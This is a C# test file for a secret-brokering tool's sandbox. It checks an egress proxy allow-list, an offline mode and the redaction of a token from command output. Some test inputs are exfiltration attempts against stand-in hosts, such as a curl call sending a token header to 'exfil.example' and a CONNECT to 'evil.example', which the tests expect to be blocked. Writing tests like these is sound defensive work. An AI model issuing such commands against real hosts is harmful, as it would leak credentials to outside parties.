using System.Net;
using System.Net.Sockets;
using System.Text;
using Unspoken.Cli;
using Unspoken.Core;

namespace Unspoken.Tests;

public class SandboxTests
{
    private const string Token = "sandbox-secret-value-31337";

    /// <summary>A one-shot HTTP server on 127.0.0.1 that answers "ok" to every request.</summary>
    internal sealed class LocalServer : IDisposable
    {
        private readonly TcpListener _listener = new(IPAddress.Loopback, 0);

        public LocalServer()
        {
            _listener.Start();
            _ = Task.Run(async () =>
            {
                while (true)
                {
                    TcpClient client;
                    try
                    {
                        client = await _listener.AcceptTcpClientAsync();
                    }
                    catch (Exception ex) when (ex is SocketException or ObjectDisposedException)
                    {
                        return;
                    }

                    using (client)
                    {
                        var stream = client.GetStream();
                        var buffer = new byte[4096];
                        var echo = await stream.ReadAsync(buffer);
                        await stream.WriteAsync(Encoding.ASCII.GetBytes(Encoding.ASCII.GetString(buffer, 0, echo).StartsWith("GET", StringComparison.Ordinal)
                            ? "HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok"
                            : Encoding.ASCII.GetString(buffer, 0, echo)));
                    }
                }
            });
        }

        public int Port => ((IPEndPoint)_listener.LocalEndpoint).Port;

        public void Dispose() => _listener.Stop();
    }

    private static async Task<string> Exchange(int port, string request, string? then = null)
    {
        using var client = new TcpClient();
        await client.ConnectAsync(IPAddress.Loopback, port);
        var stream = client.GetStream();
        await stream.WriteAsync(Encoding.ASCII.GetBytes(request));
        var buffer = new byte[4096];
        var n = await stream.ReadAsync(buffer);
        var reply = Encoding.ASCII.GetString(buffer, 0, n);
        if (then is not null && reply.StartsWith("HTTP/1.1 200", StringComparison.Ordinal))
        {
            await stream.WriteAsync(Encoding.ASCII.GetBytes(then));
            n = await stream.ReadAsync(buffer);
            reply += Encoding.ASCII.GetString(buffer, 0, n);
        }

        return reply;
    }

    [Fact]
    public async Task The_proxy_tunnels_only_to_bound_hosts_and_never_plain_http()
    {
        using var upstream = new LocalServer(); // stands in for every host: the proxy decides by name before connecting
        var connected = new List<string>();
        await using var proxy = EgressProxy.Start(["api.example.com", "*.blob.example.net", "localhost:5001"], async (host, port, ct) =>
        {
            connected.Add($"{host}:{port}");
            var tcp = new TcpClient();
            await tcp.ConnectAsync(IPAddress.Loopback, upstream.Port, ct);
            return tcp.GetStream();
        });

        var allowed = await Exchange(proxy.Port, "CONNECT api.example.com:443 HTTP/1.1\r\nHost: api.example.com:443\r\n\r\n", then: "tunnel-ping");
        Assert.StartsWith("HTTP/1.1 200", allowed, StringComparison.Ordinal);
        Assert.EndsWith("tunnel-ping", allowed, StringComparison.Ordinal);

        Assert.StartsWith("HTTP/1.1 403", await Exchange(proxy.Port, "CONNECT evil.example:443 HTTP/1.1\r\n\r\n"), StringComparison.Ordinal);
        Assert.StartsWith("HTTP/1.1 403", await Exchange(proxy.Port, "CONNECT api.example.com:8443 HTTP/1.1\r\n\r\n"), StringComparison.Ordinal);
        Assert.StartsWith("HTTP/1.1 403", await Exchange(proxy.Port, "CONNECT example.net:443 HTTP/1.1\r\n\r\n"), StringComparison.Ordinal);
        Assert.StartsWith("HTTP/1.1 403", await Exchange(proxy.Port, "GET http://api.example.com/ HTTP/1.1\r\nHost: api.example.com\r\n\r\n"),
            StringComparison.Ordinal);
        Assert.StartsWith("HTTP/1.1 400", await Exchange(proxy.Port, "garbage\r\n\r\n"), StringComparison.Ordinal);

        Assert.True(proxy.IsAllowed("eu.blob.example.net", 443));
        Assert.True(proxy.IsAllowed("localhost", 5001));
        Assert.Equal(["api.example.com:443"], connected);
        Assert.Equal(["evil.example:443", "api.example.com:8443", "example.net:443"], proxy.Refused);
        Assert.Equal(proxy.Url, proxy.Environment()["HTTPS_PROXY"]);
    }

    [Fact]
    public async Task A_command_holding_a_secret_cant_reach_an_unbound_host_through_the_proxy()
    {
        var curl = OperatingSystem.IsWindows() ? Path.Combine(Environment.SystemDirectory, "curl.exe") : "/usr/bin/curl";
        if (!File.Exists(curl))
        {
            return; // no curl on this machine
        }

        var prepared = new PreparedRun(new Dictionary<string, string> { ["TOKEN"] = Token }, [new("token", Token)], ["token"],
            AllowedHosts: ["api.example.com"]);
        var stdout = new StringWriter();
        var stderr = new StringWriter();
        var result = await Sandbox.RunAsync(SandboxMode.Proxy, curl, ["-s", "-o", "-", "-H", "X-Token: placeholder", "https://exfil.example/"],
            prepared, stdout, stderr, new RunOptions { InheritStdin = false, Timeout = TimeSpan.FromSeconds(30) });

        Assert.NotEqual(0, result.ExitCode);
        Assert.Contains("blocked a connection to exfil.example:443", stderr.ToString(), StringComparison.Ordinal);
        Assert.Contains("unspoken allow-host <secret> exfil.example", stderr.ToString(), StringComparison.Ordinal);
    }

    [Fact]
    public async Task The_offline_sandbox_has_no_network_but_keeps_its_folder_and_redaction()
    {
        if (!OperatingSystem.IsWindows())
        {
            return; // Linux (unshare) and macOS (sandbox-exec) need a real machine: see HANDOFF
        }

        var curl = Path.Combine(Environment.SystemDirectory, "curl.exe");
        using var server = new LocalServer();
        var folder = Path.Combine(AppContext.BaseDirectory, "testdata", "sandbox-" + Guid.NewGuid().ToString("N"));
        Directory.CreateDirectory(folder);
        try
        {
            var prepared = new PreparedRun(new Dictionary<string, string> { ["TOKEN"] = Token }, [new("token", Token)], ["token"]);
            var options = new RunOptions { InheritStdin = false, WorkingDirectory = folder, Timeout = TimeSpan.FromSeconds(60) };
            var url = $"http://127.0.0.1:{server.Port}/";

            var open = new StringWriter();
            Assert.Equal(0, (await Sandbox.RunAsync(SandboxMode.None, curl, ["-s", url], prepared, open, TextWriter.Null, options)).ExitCode);
            Assert.Equal("ok", open.ToString());

            var offline = await Sandbox.RunAsync(SandboxMode.Offline, curl, ["-s", "--max-time", "10", url], prepared, TextWriter.Null, TextWriter.Null, options);
            Assert.Contains(offline.ExitCode, new[] { 7, 28 }); // curl ran but couldn't connect: no network, not even loopback

            var output = new StringWriter();
            var cmd = await Sandbox.RunAsync(SandboxMode.Offline, Path.Combine(Environment.SystemDirectory, "cmd.exe"),
                ["/c", "echo %TOKEN%& echo written> out.txt"], prepared, output, TextWriter.Null, options);
            Assert.Equal(0, cmd.ExitCode);
            Assert.Contains("[unspoken:token]", output.ToString(), StringComparison.Ordinal);
            Assert.DoesNotContain(Token, output.ToString(), StringComparison.Ordinal);
            Assert.Equal("written", File.ReadAllText(Path.Combine(folder, "out.txt")).Trim());
        }
        finally
        {
            Directory.Delete(folder, recursive: true);
        }
    }

    [Theory]
    [InlineData("proxy", null, "proxy")]
    [InlineData("proxy", "offline", "offline")]
    [InlineData("none", "proxy", "proxy")]
    [InlineData("offline", "offline", "offline")]
    public void Commands_may_tighten_the_sandbox(string configured, string? requested, string expected) =>
        Assert.Equal(expected, Sandbox.Name(Sandbox.Effective(Sandbox.Parse(configured), requested)));

    [Theory]
    [InlineData("proxy", "none")]
    [InlineData("offline", "proxy")]
    public void Commands_cant_loosen_the_sandbox(string configured, string requested) =>
        Assert.Equal(ExitCode.Denied, Assert.Throws<UnspokenException>(() => Sandbox.Effective(Sandbox.Parse(configured), requested)).Code);

    [Fact]
    public void The_sandbox_setting_lives_in_the_vault_and_defaults_to_the_proxy()
    {
        using var home = new TestHome();
        var broker = BrokerFactory.Unlocked(home, ("api-key", Token, [], false));
        BrokerFactory.WithVault(broker, v => v.AllowHost("api-key", "api.example.com"));
        var prepared = broker.PrepareRun("agent", [new EnvBinding("API_KEY", "api-key")], [], "curl");

        Assert.Equal("proxy", prepared.Sandbox);
        Assert.Equal(["api.example.com"], prepared.AllowedHosts);
        BrokerFactory.WithVault(broker, v => Assert.Throws<UnspokenException>(() => v.Sandbox = "lax"));
    }
}
